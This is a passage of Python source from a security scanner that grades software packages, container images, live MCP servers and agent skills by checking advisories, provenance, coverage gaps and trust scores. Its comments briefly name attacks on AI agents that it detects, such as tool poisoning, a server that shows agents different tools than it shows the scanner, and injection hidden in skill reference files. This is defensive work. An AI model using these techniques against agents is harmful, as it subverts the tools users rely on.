    except Exception as exc:  # noqa: BLE001 — fail-open is mandatory
        result.error = f"artifact fetch failed: {exc}"
        logger.warning("scan_package fetch failed for %s:%s", eco, name, exc_info=True)
        return result
    if not fetched.ok:
        result.error = fetched.error or "artifact fetch failed"
        return result

    # Unpacked-tree scanning is CPU-bound (a big wheel is seconds of regex work): run it
    # off the event loop so other requests keep being served. No DB/session work here.
    await asyncio.to_thread(apply_artifact_scan, result, eco, fetched)

    # Provenance verification on the exact coordinate — this is what makes A+
    # reachable for a package that publishes Sigstore/PEP-740 provenance. (Images:
    # cosign signatures, checked in ``apply_docker_image_extras`` below.)
    if getattr(settings, "scanner_verify_provenance", False) and eco != "docker":
        try:
            from src.scanner.provenance import analyze_provenance

            claimed_repo = _repo_from_manifest(fetched.packaged_manifest)
            filename = (
                Path(str(fetched.download_url).split("?", 1)[0]).name
                if (eco == "pypi" and fetched.download_url) else None
            )
            res = await analyze_provenance(
                eco, fetched.name, fetched.version,
                filename=filename,
                claimed_repo=claimed_repo,
                artifact_digest=fetched.digest,
                scan_depth=SCAN_DEPTH_ARTIFACT,
            )
            if eco == "pypi":
                _bind_pypi_declared_repo(res, fetched.packaged_manifest)
            _apply_provenance_result(result, res, claimed_repo)
        except Exception:
            logger.warning(
                "scan_package provenance wiring failed for %s:%s", eco, name, exc_info=True
            )

    # OSV for the package itself: MAL- incident history (context only, never scored) and
    # its own published advisories — one that affects the scanned version IS a finding.
    # Fetched BEFORE scoring so those findings count. Fail-open.
    _osv_checked = False
    try:
        from src.scanner.incident_history import fetch_incident_history
        _ver = (result.artifact_scan or {}).get("version") or version
        result.incident_history = await fetch_incident_history(surface, name, _ver)
        _osv_checked = ((result.incident_history or {}).get("checked") is True
                        and not (result.incident_history or {}).get("osv_failed"))
        result.findings = result.findings + _own_advisory_findings(
            name, _ver, (result.incident_history or {}).get("advisories") or [])
    except Exception:
        pass
    # The declared source repository's own published security advisories. A repo-only
    # advisory never reaches the global database or OSV (GHSA-mvf5-2qqv-rg3c), so this
    # is the only place we see it. Same finding as an OSV advisory; deduplicated by id.
    # A failed lookup or an unparseable range is disclosed, never read as clean.
    try:
        await _apply_repo_advisories(result, eco, name, fetched.packaged_manifest)
    except Exception:  # noqa: BLE001 — fail-open, but never read as clean
        _repo_advisory_lookup_failed(result, f"{eco}:{name}")
    _flag_unreadable_critical_advisories(result)
    # An ecosystem OSV covers whose lookup did not complete: "no advisories" was not
    # checked, so say so beside the answer (disclosure only, never scored).
    try:
        from src.scanner.incident_history import _OSV_ECOSYSTEM
        if (surface or "").lower() in _OSV_ECOSYSTEM and not _osv_checked:
            result.coverage_gaps = {**(result.coverage_gaps or {}),
                                    "advisory_lookup": "failed"}
    except Exception:  # noqa: BLE001 — disclosure must never break a scan
        pass

    if eco == "docker":
        # The image's installed packages → OSV (fixable CVEs, dependency-class), its
        # cosign signature/attestation → provenance, and what the layer walk read.
        from src.scanner.docker_image import apply_docker_image_extras
        await apply_docker_image_extras(result, fetched)
        # The server package the image runs (its own npm / PyPI package): its published
        # advisories count like that package's own, not like a dependency's.
        try:
            # Shares what's left of the badge path's 60 s (scan_package's callers wait
            # 60-90 s): stop by ~52 s, leaving room for the repository-advisory lookup.
            budget = min(OWN_PACKAGE_DEADLINE, _SCAN_BUDGET - (time.monotonic() - _t0))
            await _apply_image_own_package_advisories(result, fetched, deadline=budget)
        except Exception:  # noqa: BLE001 — fail-open, but never read as clean
            logger.warning("image own-package advisory lookup failed for docker:%s",
                           name, exc_info=True)
            result.coverage_gaps = {**(result.coverage_gaps or {}),
                                    "advisory_lookup": "failed"}
        # The security advisories of the repository the image says it was built from,
        # read against the tag, as npm / PyPI / crates scans read their repository's.
        try:
            await _apply_image_repo_advisories(result, fetched)
        except Exception:  # noqa: BLE001 — fail-open, but never read as clean
            _repo_advisory_lookup_failed(result, f"docker:{name}")

    result.trust_score = _calculate_trust_score(result)
    result.category_scores = _calculate_category_scores(result)
    result.certified = _certified_status(result)
    return result


def _fold_fetch_gaps(gaps: dict, eco: str, fetched) -> None:
    """Coverage gaps a fetcher reports beside its files (disclosure only):

    - Hugging Face (``packaged_manifest["hf"]["coverage"]``): text files past the
      40-file cap or the byte budget (``package_skipped``), text over 512 KB
      (``oversized_files``), per-file download failures (``fetch_failed``), a tree
      listing that failed (``tree_unavailable``), and the custom ``.py`` code among
      them (``custom_code_unread``).
    - Docker (``image["layers"]["layers_skipped"]``): layers the walk did not read
      (``image_layers_unread`` + the most common reason).
    """
    try:
        if eco == "huggingface":
            hf = ((getattr(fetched, "packaged_manifest", None) or {}).get("hf") or {})
            cov = hf.get("coverage") if isinstance(hf.get("coverage"), dict) else {}
            for src, key in (("over_cap", "package_skipped"),
                             ("oversized", "oversized_files"),
                             ("fetch_failed", "fetch_failed"),
                             ("custom_code_unread", "custom_code_unread")):
                n = int(cov.get(src) or 0)
                if n > 0:
                    gaps[key] = int(gaps.get(key) or 0) + n
            if cov.get("tree_unavailable") is True:
                gaps["tree_unavailable"] = True
        elif eco == "docker":
            image = getattr(fetched, "image", None)
            layers = (image or {}).get("layers") if isinstance(image, dict) else None
            skipped = (layers or {}).get("layers_skipped") if isinstance(layers, dict) else None
            rows = [r for r in (skipped or []) if isinstance(r, dict)
                    and int(r.get("count") or 0) > 0]
            n = sum(int(r["count"]) for r in rows)
            if n > 0:
                gaps["image_layers_unread"] = n
                top = max(rows, key=lambda r: int(r["count"]))
                if isinstance(top.get("reason"), str) and top["reason"].strip():
                    gaps["image_layers_reason"] = top["reason"].strip()[:60]
    except Exception:  # noqa: BLE001 — disclosure must never break a scan
        logger.warning("coverage gap fold failed for %s", eco, exc_info=True)


def apply_artifact_scan(result: ScanResult, eco: str, fetched) -> None:
    """The offline part of :func:`scan_package`: run the static engine over an unpacked
    artifact and fill ``result`` (findings, coverage, artifact metadata). Pure — no
    network — so the static corpus gate (``scripts/corpus/run_static_corpus.py``) runs
    exactly the code production runs. Provenance, OSV advisories and scoring follow in
    the caller."""
    from src.scanner.artifact_scan import (
        _registry_snapshot,
        docker_config_findings,
        huggingface_weight_findings,
        scan_artifact_files,
    )
    from src.scanner.coverage import SCAN_DEPTH_ARTIFACT, build_coverage

    oversized: list[str] = []
    detector_gaps: dict = {}
    findings, files_scanned, has_hook = scan_artifact_files(
        fetched, oversized_out=oversized, gaps_out=detector_gaps)
    # npm / PyPI: text that matches an attack pattern in detection data, a prebuilt web
    # bundle or a non-tool prompt template is not the package running it (no-op for
    # other ecosystems).
    from src.scanner.package_context import calibrate_package_findings
    findings = calibrate_package_findings(findings, fetched)
    if eco == "huggingface":
        findings = findings + huggingface_weight_findings(fetched)
    elif eco == "docker":
        # The OCI config's own signal (root/env/base) on top of the layer walk's files.
        findings = findings + docker_config_findings(fetched)
    if getattr(fetched, "deprecation", None):
        result.deprecation = fetched.deprecation
        findings = findings + [_deprecation_finding(eco, fetched.name, fetched.version,
                                                    fetched.deprecation)]
    if getattr(fetched, "yanked", False) is True:
        findings = findings + [_yank_finding(fetched.name, fetched.version,
                                             getattr(fetched, "yanked_reason", None))]
    result.findings = findings
    result.files_scanned = files_scanned
    result.total_scannable_files = files_scanned
    # A big artifact is read bounded: binaries / media / test data past the budget are
    # skipped so the code still gets scanned. When any skipped member is one the engine
    # would have read, the grade covers only part of the package: say so through the
    # same disclosure a capped repo scan uses (sampled + the larger total; it is signed
    # into the attestation and keeps the Certified full-coverage check from passing).
    skipped = getattr(fetched, "skipped", None)
    if skipped is not None and getattr(skipped, "scannable", 0) > 0:
        result.sampled = True
        result.total_scannable_files = files_scanned + skipped.scannable
    # Coverage gaps (disclosure only; `sampled` above is unchanged): source files over
    # the 500 KB read cap, kept or dropped at unpack, and members the bounded unpack
    # skipped. Stated beside the answer so a partial read never reads as clean.
    gaps: dict = {}
    n_over = len(oversized) + int(getattr(skipped, "oversized_scannable", 0) or 0)
    if n_over:
        gaps["oversized_files"] = n_over
    if skipped is not None and int(getattr(skipped, "scannable", 0) or 0) > 0:
        gaps["package_skipped"] = int(skipped.scannable)
    if eco != "docker":
        # Files named as agent instructions over the read cap (SKILL.md, AGENTS.md,
        # CLAUDE.md, mcp.json) are not read at all: ``oversized_agent_files`` (Review).
        # Other agent text and OpenAPI specs over the cap are disclosed only. A container
        # image's files are the base OS's.
        big = [p for p, af in (fetched.files or {}).items()
               if getattr(af, "text", None) and len(af.text) > _MAX_FILE_SIZE
               and not _should_skip_path(p)]
        agent_over = [p for p in big if is_oversized_agent_file(p)]
        if agent_over:
            gaps["oversized_agent_files"] = len(agent_over)
        # Not source files, so not in ``oversized`` yet (CLAUDE.md, skills/x/notes.md).
        extra = len({p for p in big if is_oversized_agent_file(p)
                     or is_oversized_display_file(p)} - set(oversized))
        if extra:
            gaps["oversized_files"] = int(gaps.get("oversized_files") or 0) + extra
    _fold_fetch_gaps(gaps, eco, fetched)
    # Files a per-file detector raised on and skipped (fail-open; ``scan_errors``).
    for k, v in detector_gaps.items():
        gaps[k] = int(gaps.get(k) or 0) + int(v or 0)
    # Python bytecode in an sdist (never read): medium + the gap. Wheels and images are
    # not graded (bytecode is normal there).
    from src.scanner.bytecode import artifact_bytecode
    _bc_findings, _bc_gaps = artifact_bytecode(fetched)
    result.findings = result.findings + _bc_findings
    gaps.update(_bc_gaps)
    # Compiled programs in an npm tarball or sdist (in a wheel or a platform package
    # only inside a skill or plugin it ships; images not graded): never read.
    from src.scanner.native_binary import artifact_native
    _nb_findings, _nb_gaps = artifact_native(fetched)
    result.findings = result.findings + _nb_findings
    gaps.update(_nb_gaps)
    result.coverage_gaps = gaps
    # Declared-scope manifest shipped INSIDE the artifact (same file the repo scan reads
    # at the repo root). Fail-open: absent/malformed = no declaration. The behavioral
    # tier judges observed egress against these declared hosts.
    result.declared_scope = _declared_scope_from_artifact(fetched.files)
    result.env_reads = _env_reads_from_artifact(fetched.files)
    result.primary_language = (
        "JavaScript/TypeScript" if eco == "npm"
        else "Rust" if eco == "crates"
        else "ML Model" if eco == "huggingface"
        else "Container image" if eco == "docker"
        else "Python"
    )
    if fetched.description:
        result.description = fetched.description.strip()[:180]
    result.has_readme = any(
        Path(p).name.lower().startswith("readme") for p in fetched.files
    )
    result.has_license = any(
        Path(p).name.lower().startswith(("license", "licence", "copying"))
        for p in fetched.files
    )
    _hf = (fetched.packaged_manifest or {}).get("hf") if eco == "huggingface" else None
    if isinstance(_hf, dict) and _hf.get("license"):
        result.has_license = True  # HF declares it in the model card, not a LICENSE file
    result.artifact_scan = {
        "ok": True, "ecosystem": fetched.ecosystem, "name": fetched.name,
        "version": fetched.version, "kind": fetched.kind, "digest": fetched.digest,
        "download_url": fetched.download_url, "file_count": fetched.file_count,
        "unpacked_size": fetched.unpacked_size, "has_install_hook": has_hook,
        # Is this package a runnable MCP server? (→ the UI offers stdio 1-click
        # deeplinks with `npx -y <pkg>` / `uvx <pkg>`, not just an install command.)
        "is_mcp_server": _looks_like_mcp_server(eco, fetched.name, fetched.packaged_manifest),
        "published_at": getattr(fetched, "published_at", None),
    }
    if skipped is not None and getattr(skipped, "count", 0) > 0:
        result.artifact_scan["skipped"] = skipped.summary()
    if isinstance(_hf, dict):
        from src.scanner.hf_facts import model_card_facts
        result.artifact_scan["model_card"] = model_card_facts(_hf)
    _repo_url = (fetched.packaged_manifest or {}).get("repository") \
        if eco == "crates" else None
    if isinstance(_repo_url, str) and _repo_url:
        result.artifact_scan["repository"] = _repo_url[:300]
    if eco == "crates" and (fetched.packaged_manifest or {}).get("license"):
        result.has_license = True  # crates.io records the SPDX license per version
    if result.artifact_scan["is_mcp_server"]:
        from src.scanner.mcp_tool_list import static_tool_list
        result.tool_list = static_tool_list(fetched.files)
    result.coverage = build_coverage(
        surface=eco,
        artifact_digest=fetched.digest,
        scan_depth=SCAN_DEPTH_ARTIFACT,
        db_snapshots={"registry": _registry_snapshot()},
    )


def _declared_source_slug(eco: str, manifest: dict | None) -> str | None:
    """The GitHub ``owner/repo`` a package declares as its source: npm and crates
    ``repository``, PyPI's declared repository. None for anything else."""
    m = manifest if isinstance(manifest, dict) else {}
    if eco == "npm":
        return _github_slug(_repo_from_manifest(m) or "", allow_shorthand=True)
    if eco == "crates":
        return _github_slug(str(m.get("repository") or ""))
    if eco == "pypi":
        return _github_slug(str(m.get("declared_repository") or ""))
    return None


async def _apply_repo_advisories(result, eco: str, name: str, manifest: dict | None) -> None:
    from src.config import settings
    from src.scanner.incident_history import (
        _OSV_ECOSYSTEM,
        advisory_order,
        enrich_cvss,
        fetch_repo_advisories,
        merge_advisories,
        summarize_repo_advisories,
    )

    osv_eco = _OSV_ECOSYSTEM.get(eco)
    version = (result.artifact_scan or {}).get("version")
    slug = _declared_source_slug(eco, manifest)
    if not (osv_eco and version and slug):
        return
    got = await fetch_repo_advisories(slug, getattr(settings, "github_token", None))
    if got.get("checked") is not True:
        result.coverage_gaps = {**(result.coverage_gaps or {}),
                                "repo_advisory_lookup": "failed"}
        return
    mine = summarize_repo_advisories(got.get("advisories") or [], osv_eco, name, version)
    if not mine:
        return
    inc = dict(result.incident_history or {})
    existing = [dict(a) for a in (inc.get("advisories") or []) if isinstance(a, dict)]
    # The same advisory already read from OSV keeps its entry, and takes the CVSS score
    # the repository lists (OSV records carry only a vector).
    if existing:
        enrich_cvss(existing, mine)
        inc["advisories"] = existing
        result.incident_history = inc
    extra = merge_advisories(existing, mine)
    if not extra:
        return
    inc["advisories"] = sorted(existing + extra, key=advisory_order)[:20]
    result.incident_history = inc
    result.findings = result.findings + _own_advisory_findings(name, version, extra)
    n = sum(1 for a in extra if a.get("range_unparsed"))
    if n:
        result.coverage_gaps = {**(result.coverage_gaps or {}),
                                "repo_advisory_range_unparsed": n}


def _flag_unreadable_critical_advisories(result) -> None:
    """A critical advisory from the vulnerability database (OSV) naming this package,
    whose range we could not read against the scanned version (a commit range, a
    version we cannot parse): disclosed as ``advisory_range_unparsed``, which withholds
    the Certified mark. Never a finding and never the answer: it was not read as
    affecting. Runs after the repository advisories, which can supply a CVSS score."""
    from src.scanner.incident_history import unreadable_critical_advisories

    inc = result.incident_history or {}
    n = unreadable_critical_advisories(inc.get("advisories") or [],
                                       inc.get("unreadable_critical") or [])
    if n:
        result.coverage_gaps = {**(result.coverage_gaps or {}),
                                "advisory_range_unparsed": n}


def _repo_advisory_lookup_failed(result, what: str) -> None:
    """A repository-advisory lookup that raised: disclosed as a failed lookup (never read
    as "no advisories") and logged."""
    logger.warning("repo advisory lookup failed for %s", what, exc_info=True)
    result.coverage_gaps = {**(result.coverage_gaps or {}),
                            "repo_advisory_lookup": "failed"}


async def _apply_image_repo_advisories(result, fetched) -> None:
    """A container image whose ``org.opencontainers.image.source`` label names a GitHub
    repository: that repository's published security advisories for its own package,
    read against the release the image tag names (or, when the tag names none, such as
    ``latest``, the ``org.opencontainers.image.version`` label). One that affects the
    release is a finding, exactly like a package's own advisory. One that cannot be
    read against the tag with confidence is listed and disclosed
    (``repo_advisory_unmatched``), never affected. A failed lookup is disclosed
    (``repo_advisory_lookup``), never read as clean. Without the label there is
    nothing to read: an image's README link is not a declared source."""
    from src.config import settings
    from src.scanner.incident_history import (
        advisory_order,
        enrich_cvss,
        fetch_repo_advisories,
        image_tag_version,
        merge_advisories,
        summarize_image_repo_advisories,
    )

    image = getattr(fetched, "image", None)
    if not isinstance(image, dict):
        return
    slug = _github_slug(str(image.get("source_label") or ""))
    if not slug:
        return
    tag = str(image.get("tag") or getattr(fetched, "version", "") or "")
    if image_tag_version(tag) is None and image_tag_version(image.get("version_label")):
        tag = str(image.get("version_label"))
    got = await fetch_repo_advisories(slug, getattr(settings, "github_token", None))
    if got.get("checked") is not True:
        result.coverage_gaps = {**(result.coverage_gaps or {}),
                                "repo_advisory_lookup": "failed"}
        return
    mine = summarize_image_repo_advisories(got.get("advisories") or [], slug, tag)
    if not mine:
        return
    inc = dict(result.incident_history or {})
    existing = [dict(a) for a in (inc.get("advisories") or []) if isinstance(a, dict)]
    enrich_cvss(existing, mine)
    extra = merge_advisories(existing, mine)
    inc["advisories"] = sorted(existing + extra, key=advisory_order)[:20]
    result.incident_history = inc
    result.findings = result.findings + _own_advisory_findings(
        getattr(fetched, "name", "") or "", image_tag_version(tag) or tag, extra)
    gaps = {}
    n = sum(1 for a in extra if a.get("unmatched"))
    if n:
        gaps["repo_advisory_unmatched"] = n
    n = sum(1 for a in extra if a.get("range_unparsed"))
    if n:
        gaps["repo_advisory_range_unparsed"] = n
    if gaps:
        result.coverage_gaps = {**(result.coverage_gaps or {}), **gaps}


OWN_PACKAGE_DEADLINE = 10.0
_SCAN_BUDGET = 52.0


async def _apply_image_own_package_advisories(result, fetched,
                                              deadline: float = OWN_PACKAGE_DEADLINE) -> None:
    """The npm / PyPI package a container image runs (found from its entrypoint and
    contents by :func:`src.scanner.docker_image.own_packages`): that package's own
    published advisories count like a package scan's own. A registry release is read by
    version; a source build by the date rule in :mod:`src.scanner.docker_image` (an
    advisory counts only when its first fix was published after the commit the image's
    revision label names, verified against the repo the package's metadata names; the
    label can only add findings). The matching inventory ``dependency`` finding is then
    dropped, so one advisory is counted once. A lookup that doesn't complete within the
    deadline is disclosed (``advisory_lookup``), never read as clean. No package found:
    nothing changes."""
    from src.scanner.docker_image import own_packages, own_packages_history
    from src.scanner.incident_history import advisory_order, merge_advisories

    owned = own_packages(fetched)
    if not owned:
        return
    cfg = ((getattr(fetched, "packaged_manifest", None) or {}).get("docker") or {}).get(
        "config") or {}
    labels = cfg.get("Labels") if isinstance(cfg.get("Labels"), dict) else {}
    if deadline < 1.0:
        # No time left in the scan's budget: disclosed, never read as clean.
        histories = [{"checked": False} for _ in owned]
    else:
        histories = await own_packages_history(owned, labels, deadline=deadline)
    inc = dict(result.incident_history or {})
    existing = [dict(a) for a in (inc.get("advisories") or []) if isinstance(a, dict)]
    added: list[dict] = []
    failed = False
    listed = []
    for pkg, got in zip(owned, histories):
        row = {"ecosystem": pkg.surface, "name": pkg.name, "version": pkg.version,
               "origin": pkg.origin}
        if got.get("commit"):
            row["commit"] = got["commit"]
        listed.append(row)
        if got.get("checked") is not True:
            failed = True
            continue
        shown = pkg.version if pkg.origin == "registry" else (
            f"{pkg.version}, built from {got['commit']['sha'][:12]}" if got.get("commit")
            else pkg.version)
        mine = [{**a, "package": f"{pkg.name}@{pkg.version}"}
                for a in (got.get("advisories") or []) if isinstance(a, dict)]
        extra = merge_advisories(existing + added, mine)
        added.extend(extra)
        result.findings = result.findings + _own_advisory_findings(pkg.name, shown, extra)
        # A source build's version field means nothing, so the inventory's version-based
        # copies of every advisory the date rule read are dropped too (affected ones are
        # now the package's own; cleared ones were never about this build).
        _drop_inventory_copies(result, pkg.name, extra if pkg.origin == "registry" else [
            {**a, "affects_scanned_version": True} for a in mine])
        # The package's malware history and unreadable criticals, as a package scan
        # carries them (registry releases only; the date rule reads no version).
        if got.get("unreadable_critical"):
            inc["unreadable_critical"] = list(dict.fromkeys(
                list(inc.get("unreadable_critical") or []) + list(got["unreadable_critical"])))
        if got.get("current_version_affected") is True:
            inc["current_version_affected"] = True
            inc["has_incident"] = True
            inc["incidents"] = (list(inc.get("incidents") or [])
                                + list(got.get("incidents") or []))[:10]
            inc["count"] = len(inc["incidents"])
    if added:
        inc["advisories"] = sorted(existing + added, key=advisory_order)[:20]
    if added or inc != (result.incident_history or {}):
        result.incident_history = inc
    if isinstance(result.artifact_scan, dict) and isinstance(
            result.artifact_scan.get("image"), dict):
        result.artifact_scan["image"]["server_packages"] = listed
    if failed:
        result.coverage_gaps = {**(result.coverage_gaps or {}), "advisory_lookup": "failed"}
    _flag_unreadable_critical_advisories(result)


def _drop_inventory_copies(result, pkg_name: str, advisories: list[dict]) -> None:
    """Remove the image inventory's ``dependency`` finding for an advisory that is now
    the server package's own (same package, same id or alias), and its count."""
    ids: set = set()
    for a in advisories:
        if a.get("affects_scanned_version"):
            ids |= {str(a.get("id") or "")} | {str(x) for x in (a.get("aliases") or [])}
    ids.discard("")
    if not ids:
        return
    keep, dropped = [], []
    for f in result.findings:
        name = getattr(f, "name", "") or ""
        if getattr(f, "category", None) == "dependency" and name.startswith(
                "Vulnerable dependency: "):
            try:
                coord, vid = name.split(": ", 1)[1].rsplit(" (", 1)
                dep_name = coord.rsplit("@", 1)[0]
            except ValueError:
                keep.append(f)
                continue
            if dep_name == pkg_name and vid.rstrip(")") in ids:
                dropped.append(f)
                continue
        keep.append(f)
    if not dropped:
        return
    result.findings = keep
    sc = result.supply_chain if isinstance(result.supply_chain, dict) else None
    if sc and isinstance(sc.get("counts"), dict):
        counts = dict(sc["counts"])
        for f in dropped:
            sev = getattr(f, "severity", None)
            if counts.get(sev):
                counts[sev] -= 1
        result.supply_chain = {**sc, "counts": counts,
                               "unique_vulns": max(0, int(sc.get("unique_vulns") or 0)
                                                   - len(dropped))}


def _own_advisory_findings(name: str, version: str | None, advisories: list[dict]) -> list:
    """A published advisory (GHSA / PYSEC / CVE) against the package ITSELF that affects
    the scanned version: a known, current vulnerability in exactly what you'd install."""
    out = []
    for a in advisories:
        if not a.get("affects_scanned_version"):
            continue
        fixed = a.get("fixed_in")
        ids = ", ".join([a.get("id") or ""] + list(a.get("aliases") or [])[:2]).strip(", ")
        out.append(Finding(
            category="known_vulnerability",
            name=("Published advisory affects this version: "
                  f"{a.get('summary') or a.get('id')}")[:160],
            severity=a.get("severity") or "medium",
            file_path=a.get("source") or "registry advisory",
            line_number=0,
            snippet=f"{name}@{version}: {ids}"[:300],
            remediation=(f"Upgrade to {fixed} or later, which fixes this advisory." if fixed
                         else "No fixed release is listed; avoid this package or isolate it."),
        ))
    return out


# The scan error for an MCP server that refuses ``initialize`` until the caller signs
# in (HTTP 401, or any error with a ``WWW-Authenticate: Bearer`` challenge; a bare 403
# keeps the generic error, since a WAF block is not sign-in). Passed through as the
# public API's error detail; carries no "not found" so routers answer it 422, not 404.
MCP_SIGNIN_REQUIRED_ERROR = (
    "This MCP server requires sign-in (OAuth), so its tool list isn't public and "
    "can't be scanned. Scan its source repo or package instead."
)


async def scan_mcp(endpoint_url: str) -> ScanResult:
    """Grade a LIVE MCP server by its endpoint URL (roadmap §2.D). Handshakes the
    server, enumerates its advertised ``tools/list`` (+ resources/prompts), and
    scores the SERVED surface — tool-poisoning in descriptions, input-schema risk,
    dangerous-capability taxonomy + lethal trifecta, annotation truthfulness.

    ``coverage.surface = "mcp"``, ``scan_depth = "artifact+live"`` (live-observed,
    point-in-time — the served surface can change, so this is not offline-recompute
    anchored). Fail-open: a handshake failure returns a ScanResult with ``.error``.
    """
    from src.scanner.coverage import SCAN_DEPTH_ARTIFACT_LIVE, build_coverage
    from src.scanner.mcp_scan import (
        MCP_FAILURE_AUTH_REQUIRED,
        analyze_mcp,
        compute_tool_digests,
        fetch_mcp_tools,
    )

    result = ScanResult(repo=f"mcp:{endpoint_url}", stars=0, description="", framework="")
    result.is_mcp_server = True
    data = await fetch_mcp_tools(endpoint_url)
    if not data:
        if getattr(data, "reason", None) == MCP_FAILURE_AUTH_REQUIRED:
            result.error = MCP_SIGNIN_REQUIRED_ERROR
            return result
        result.error = (
            "Could not handshake the MCP server — check it's a reachable "
            "Streamable-HTTP endpoint (stdio/SSE-only servers aren't supported yet)."
        )
        return result

    mcp = analyze_mcp(
        data.get("tools"),
        resources=data.get("resources"),
        prompts=data.get("prompts"),
        server_info=data.get("server_info"),
        server_url=endpoint_url,
    )
    result.findings = mcp.findings
    # Skills the server ships (io.modelcontextprotocol/skills): every SKILL.md, its
    # frontmatter and bundled files, graded like a skill and checked against the
    # server's own manifest. Absent for servers that do not declare the extension.
    _skills = None
    if isinstance(data.get("skills"), dict):
        from src.scanner.mcp_skills import analyze_server_skills
        _skills = analyze_server_skills(data.get("skills"))
        result.findings.extend(_skills.findings)
    # A server that serves agents different tools than it served the scanner: grade the
    # agent's view too (its poisoning is what reaches an agent) and report the switch.
    from src.scanner.mcp_scan import client_view_findings, oversize_findings
    result.findings.extend(oversize_findings(data.get("lists_too_large")))
    _view = data.get("client_view")
    _view_gaps: dict = {}
    if _view and _view.get("differs"):
        result.findings.extend(client_view_findings(_view, data.get("tools")))
        _seen = {(f.name, f.file_path) for f in result.findings}
        _vmcp = analyze_mcp(_view.get("tools"), server_info=data.get("server_info"),
                            server_url=endpoint_url)
        _view_gaps = _vmcp.coverage_gaps
        for f in _vmcp.findings:
            if (f.name, f.file_path) not in _seen:
                result.findings.append(f)
    # Pin the served tool definitions, one digest per tool name. A later scan whose
    # digest differs proves the server changed what it serves (the rug-pull), and a
    # gate can bind an authorization to the named tool that was graded.
    result.tool_digests = compute_tool_digests(data.get("tools"))
    result.tool_manifest_digest = _compute_manifest_digest(result.tool_digests)
    # The observation of that read binds to the same catalog digest (TRACE #443).
    _obs = data.get("observation")
    if isinstance(_obs, dict):
        result.mcp_observation = {**_obs, "toolManifestDigest": result.tool_manifest_digest}
    # Icons are not in the signed digests (they stay agentavow.mcp-tool-definition.v1).
    # Their own fingerprint is an unsigned watch signal: a changed icon alerts a watcher
    # without touching the attestation. None when tools/list was not read.
    # Skills: their own signed digests over the server's own manifest. The tool
    # digests above stay agentavow.mcp-tool-definition.v1 and never include a skill.
    from src.scanner.mcp_skills import skill_digest_state
    (result.skill_digests, result.skill_manifest_digest,
     result.skills_observed) = skill_digest_state(
        data.get("skills") if "skills" in data else None)
    from src.scanner.mcp_icons import compute_icon_fingerprint
    result.icon_fingerprint = (
        None if data.get("tools_list_failed")
        else compute_icon_fingerprint(data.get("tools"), data.get("server_info")))
    from src.scanner.mcp_tool_list import build_tool_list
    result.tool_list = build_tool_list(data.get("tools"))
    from src.preflight.tool_review import tool_review_facts
    result.files_scanned = mcp.tool_count
    result.total_scannable_files = mcp.tool_count
    result.primary_language = "MCP"
    _server = (mcp.server_name or "").strip()
    _n = mcp.tool_count or 0
    result.description = (
        f"{_server} — MCP server · {_n} tool{'' if _n == 1 else 's'}"
        if _server else f"MCP server · {_n} tool{'' if _n == 1 else 's'}"
    )
    if mcp.tool_count and not mcp.lethal_trifecta and result.critical_count == 0:
        result.positive_signals.append(f"{mcp.tool_count} tools enumerated · no lethal trifecta")
    result.artifact_scan = {
        "surface": "mcp", "server_name": mcp.server_name,
        "tool_count": mcp.tool_count, "resource_count": mcp.resource_count,
        "prompt_count": mcp.prompt_count, "capabilities": mcp.capabilities,
        "lethal_trifecta": mcp.lethal_trifecta,
        "blast_radius": mcp.blast_radius,
        # Per-tool facts the store review rules ask about (title, hints, name length,
        # read/write split). Unsigned display data for Connector Preflight; not scored.
        "review_facts": tool_review_facts(data.get("tools")),
    }
    if _skills is not None:
        result.artifact_scan["skill_count"] = len(_skills.skills)
        result.artifact_scan["skills"] = _skills.skills
    result.coverage = build_coverage(
        surface="mcp", scan_depth=SCAN_DEPTH_ARTIFACT_LIVE, live_observed=True,
    )
    # Coverage gaps: a tools/list that failed, or a paged tool list read only in part
    # (``pages_read`` pages), is not the whole tool set; an advertised resources/ or
    # prompts/list that could not be read (or was too large) leaves agent-facing text
    # unread. Each of these reads Review (verdict.decide; Kenne 2026-10-20).
    _gaps: dict = {}
    if data.get("tools_list_failed"):
        _gaps["tool_list_unread"] = True
    if data.get("tools_more_pages"):
        _gaps["tool_list_paged"] = True
        _pages = data.get("tools_pages_read")
        if isinstance(_pages, int) and not isinstance(_pages, bool) and _pages > 0:
            _gaps["pages_read"] = _pages
    _lists = {"resources/list": "resource", "prompts/list": "prompt"}
    for _m in data.get("lists_unread") or ():
        if _m in _lists:
            _gaps[f"{_lists[_m]}_list_unread"] = True
    for _m in data.get("lists_too_large") or ():
        if _m in _lists:
            _gaps[f"{_lists[_m]}_list_too_large"] = True
    # Skills the server ships that were not read in full, or that it generates on
    # request (no manifest to pin); each reads Review (verdict.decide).
    if _skills is not None:
        _gaps.update(_skills.coverage_gaps)
    # Encoded agent-facing text the decode budget did not cover (both views).
    for _g in (mcp.coverage_gaps, _view_gaps):
        for _k, _v in (_g or {}).items():
            _gaps[_k] = int(_gaps.get(_k) or 0) + int(_v)
    result.coverage_gaps = _gaps
    result.trust_score = _calculate_trust_score(result)
    result.category_scores = _calculate_category_scores(result)
    result.certified = _certified_status(result)
    return result


def _extract_skill_refs(text: str, skill_dir: str, blobs: list[str]) -> list[str]:
    """Blob paths a SKILL.md references — markdown links + inline file paths — resolved
    against the skill dir then the repo root. Powers reference-graph closure so an
    injection in a deep progressive-disclosure file the SKILL.md points to still gets
    scanned. Skips URLs; only returns paths that actually exist in the tree."""
    import posixpath
    import re as _re

    blobset = set(blobs)
    exts = "md|markdown|sh|bash|zsh|py|js|ts|rb|pl|ps1|json|txt|yaml|yml"
    refs: list[str] = []
    for m in _re.finditer(rf"""[(\s"'`]((?:\./|\.\./|/)?[\w./-]+\.(?:{exts}))""", text):
        raw = m.group(1)
        if raw.startswith(("http", "//")) or "://" in raw:
            continue
        raw = raw.lstrip("/")
        candidates = []
        if skill_dir:
            candidates.append(posixpath.normpath(f"{skill_dir}/{raw}"))
        candidates.append(posixpath.normpath(raw))
        for c in candidates:
            if c in blobset and c not in refs:
                refs.append(c)
                break
    return refs


async def scan_skill(owner: str, repo: str, skill: str | None = None) -> ScanResult:
    """Grade an OpenClaw / Agent SKILL living in a GitHub repo (roadmap §2.D). Finds
    the SKILL.md, fetches the manifest + bundled scripts + lifecycle-hook files, and
    STATICALLY grades the capability surface — the auto-exec `allowed-tools` grant,
    always-loaded-description injection, lifecycle-hook escalation, and env-exfil in
    scripts. ``coverage.surface = openclaw``, scan_depth = artifact. Fail-open.

    A repo can hold MANY skills (e.g. anthropics/skills). ``skill`` names one of them
    by its directory (``skills/pdf``) or folder name (``pdf``) and grades only that
